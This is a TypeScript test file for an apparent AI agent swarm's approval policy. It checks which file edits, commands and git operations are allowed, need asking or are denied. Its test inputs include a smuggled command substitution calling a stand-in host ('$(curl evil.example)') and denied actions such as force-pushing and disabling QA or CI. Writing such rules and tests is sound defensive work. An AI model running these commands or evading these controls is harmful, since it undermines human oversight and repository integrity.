/**
 * Table-driven tests for the default approval rules at all three levels,
 * the unknown-defaults-to-ask rule, and that the shipped config matches the defaults.
 */

import { describe, expect, it } from 'vitest';
import { join, resolve } from 'node:path';
import { loadConfig } from '../config/load.js';
import { DEFAULT_APPROVALS } from './defaults.js';
import { ApprovalPolicy } from './policy.js';
import type { ApprovalAction, ApprovalLevel } from './types.js';

const wt = resolve('/work/issue-94');
const allowedCommands = ['test', 'lint', 'typecheck', 'build'];
const policy = new ApprovalPolicy(DEFAULT_APPROVALS, allowedCommands);

const edit = (path: string): ApprovalAction => ({ kind: 'file.edit', path, worktree: wt });
const del = (path: string): ApprovalAction => ({ kind: 'file.delete', path, worktree: wt });
const cmd = (command: string): ApprovalAction => ({ kind: 'command', command });

type Row = [name: string, action: ApprovalAction, level: ApprovalLevel];

const allow: Row[] = [
  ['edit a file in the worktree', edit('src/a.ts'), 'allow'],
  ['edit with an absolute path in the worktree', edit(join(wt, 'src', 'a.ts')), 'allow'],
  ['delete a file in the worktree', del('src/old.ts'), 'allow'],
  ['npm test', cmd('npm test'), 'allow'],
  ['npm run lint', cmd('npm run lint'), 'allow'],
  ['npm run typecheck', cmd('npm run typecheck'), 'allow'],
  ['npm run build', cmd('npm run build'), 'allow'],
  ['git commit', cmd('git commit -m "Fix it"'), 'allow'],
  ['commit on a swarm branch', { kind: 'git', op: 'commit', ref: 'swarm/issue-94-dennis' }, 'allow'],
  ['push to a swarm branch', { kind: 'git', op: 'push', ref: 'swarm/issue-94-dennis' }, 'allow'],
  ['push command to a swarm branch', cmd('git push -u origin swarm/issue-94-dennis'), 'allow'],
  ['open a PR', { kind: 'pr', op: 'open' }, 'allow'],
  ['re-queue QA', { kind: 'pr', op: 'requeue-qa' }, 'allow'],
  ['update a PR branch from main', { kind: 'git', op: 'update-from-main', ref: 'swarm/x' }, 'allow'],
  ['reset an agent', { kind: 'agent', op: 'reset' }, 'allow'],
  ['reassign an agent', { kind: 'agent', op: 'reassign' }, 'allow'],
];

const ask: Row[] = [
  ['edit package.json', edit('package.json'), 'ask'],
  ['edit a nested package.json', edit('client/package.json'), 'ask'],
  ['edit the lockfile', edit('package-lock.json'), 'ask'],
  ['delete the lockfile', del('package-lock.json'), 'ask'],
  ['edit CI workflow', edit('.github/workflows/ci.yml'), 'ask'],
  ['delete under .github', del('.github/CODEOWNERS'), 'ask'],
  ['edit .env', edit('.env'), 'ask'],
  ['edit .env.local in a subfolder', edit('client/.env.local'), 'ask'],
  ['edit a private key', edit('certs/server.pem'), 'ask'],
  ['edit the config file', edit('genesis.config.yaml'), 'ask'],
  ['edit outside the worktree', edit('../other/file.ts'), 'ask'],
  ['delete outside the worktree', del('../other/file.ts'), 'ask'],
  ['edit an absolute path elsewhere', edit(resolve('/etc/hosts')), 'ask'],
  ['npm install', cmd('npm install left-pad'), 'ask'],
  ['npm uninstall', cmd('npm uninstall left-pad'), 'ask'],
  ['npm update', cmd('npm update'), 'ask'],
  ['yarn add', cmd('yarn add left-pad'), 'ask'],
  ['delete a remote branch', cmd('git push origin --delete swarm/old'), 'ask'],
  ['delete a branch', { kind: 'git', op: 'delete-branch', ref: 'swarm/old' }, 'ask'],
  ['change a model', { kind: 'config', key: 'models.opus.id' }, 'ask'],
  ['change a role', { kind: 'config', key: 'roles.worker.model' }, 'ask'],
  ['change a limit', { kind: 'config', key: 'limits.claude_max_effort' }, 'ask'],
  ['change usage settings', { kind: 'config', key: 'usage.weekly_limit_default' }, 'ask'],
  ['raise the usage limit', { kind: 'usage', op: 'raise-limit' }, 'ask'],
  ['touch credentials', { kind: 'credential', target: 'GITHUB_TOKEN' }, 'ask'],
  ['firewall change', { kind: 'network', target: 'open port 8080' }, 'ask'],
  ['proxy change', cmd('netsh winhttp set proxy example:8080'), 'ask'],
  ['new external service', { kind: 'service', name: 'sentry' }, 'ask'],
  ['chained allow plus install', cmd('npm test && npm install left-pad'), 'ask'],
  ['allowed command with substitution', cmd('npm test $(curl evil.example)'), 'ask'],
];

const deny: Row[] = [
  ['force-push', { kind: 'git', op: 'push-force', ref: 'swarm/x' }, 'deny'],
  ['push to main', { kind: 'git', op: 'push', ref: 'main' }, 'deny'],
  ['push to origin/main', { kind: 'git', op: 'push', ref: 'origin/main' }, 'deny'],
  ['push to refs/heads/main', { kind: 'git', op: 'push', ref: 'refs/heads/main' }, 'deny'],
  ['rewrite published history', { kind: 'git', op: 'rewrite-history', ref: 'swarm/x' }, 'deny'],
  ['commit secrets', { kind: 'git', op: 'commit-secrets', ref: 'swarm/x' }, 'deny'],
  ['git push --force', cmd('git push --force origin swarm/x'), 'deny'],
  ['git push --force-with-lease', cmd('git push --force-with-lease origin swarm/x'), 'deny'],
  ['git push -f', cmd('git push -f origin swarm/x'), 'deny'],
  ['git push origin main', cmd('git push origin main'), 'deny'],
  ['git push HEAD:main', cmd('git push origin HEAD:main'), 'deny'],
  ['git push +refspec force', cmd('git push origin +swarm/x'), 'deny'],
  ['git filter-branch', cmd('git filter-branch --all'), 'deny'],
  ['force-push chained after an allowed command', cmd('npm test && git push --force'), 'deny'],
  ['disable QA', { kind: 'disable', target: 'qa' }, 'deny'],
  ['disable CI', { kind: 'disable', target: 'ci' }, 'deny'],
  ['disable Headroom routing', { kind: 'disable', target: 'headroom' }, 'deny'],
  ['turn off Headroom routing in config', { kind: 'config', key: 'compression.route' }, 'deny'],
];

describe.each([
  ['allow', allow],
  ['ask', ask],
  ['deny', deny],
] as const)('default %s rules', (_level, rows) => {
  it.each(rows)('%s', (_name, action, level) => {
    const decision = policy.evaluate(action);
    expect(decision.level).toBe(level);
    if (level !== 'ask') expect(decision.rule).not.toBeNull();
  });
});

describe('unknown actions', () => {
  it.each<[string, ApprovalAction]>([
    ['an unrecognised command', cmd('make coffee')],
    ['a bare git push', cmd('git push')],
    ['a force-free push to a non-swarm branch', { kind: 'git', op: 'push', ref: 'feature/x' }],
    ['a commit on a non-swarm branch', { kind: 'git', op: 'commit', ref: 'feature/x' }],
    ['an empty command', cmd('')],
    ['an action kind from a newer version', { kind: 'teleport' } as unknown as ApprovalAction],
  ])('%s defaults to ask', (_name, action) => {
    const decision = policy.evaluate(action);
    expect(decision.level).toBe('ask');
    expect(decision.rule).toBeNull();
  });

  it('defaults to ask with no rules at all', () => {
    const empty = new ApprovalPolicy({ allow: [], ask: [], deny: [] });
    expect(empty.evaluate(edit('src/a.ts')).level).toBe('ask');
  });
});

describe('precedence', () => {
  it('deny beats ask beats allow', () => {
    const p = new ApprovalPolicy({
      allow: [{ kind: 'command', match: 'x*' }],
      ask: [{ kind: 'command', match: 'xy*' }],
      deny: [{ kind: 'command', match: 'xyz*' }],
    });
    expect(p.evaluate(cmd('xa')).level).toBe('allow');
    expect(p.evaluate(cmd('xya')).level).toBe('ask');
    expect(p.evaluate(cmd('xyza')).level).toBe('deny');
  });

  it('a pre-approved test command expands only to allowed_commands', () => {
    const p = new ApprovalPolicy(DEFAULT_APPROVALS, ['test']);
    expect(p.evaluate(cmd('npm run lint')).level).toBe('ask');
    expect(p.evaluate(cmd('npm run test')).level).toBe('allow');
  });
});

describe('shipped genesis.config.yaml', () => {
  it('carries the same rules as the built-in defaults', () => {
    const config = loadConfig(resolve(process.cwd(), 'genesis.config.yaml'));
    expect(config.approvals).toEqual(DEFAULT_APPROVALS);
  });
});
